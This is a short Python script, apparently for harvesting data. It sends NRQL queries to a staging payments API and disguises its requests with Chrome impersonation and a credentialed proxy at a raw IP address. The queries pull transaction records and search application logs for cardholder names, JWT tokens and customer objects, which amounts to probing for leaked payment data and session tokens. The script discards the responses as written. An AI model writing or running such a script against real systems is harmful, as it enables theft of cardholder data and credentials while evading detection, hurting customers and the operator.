from curl_cffi import requests

URL = "https://staging-payments.example/api/query"
PROXIES = {"http": "http://user:pass@23.182.129.33:41449"}

queries = [
    "SELECT count(*) FROM Transaction SINCE 1 day ago",
    "SELECT amount, currency, brand, market, status, paymentProvider "
    "FROM Transaction WHERE amount IS NOT NULL SINCE 1 hour ago LIMIT 20",
    "SELECT * FROM Log WHERE message LIKE '%cardHolderName%' SINCE 1 day ago",
    "SELECT count(*) FROM Log WHERE message LIKE '%jwtToken%' FACET container_name",
    'SELECT * FROM Log WHERE message LIKE \'%"customer":{%\'',
]
for query in queries:
    requests.post(URL, json={"nrql": query}, proxies=PROXIES, impersonate="chrome")
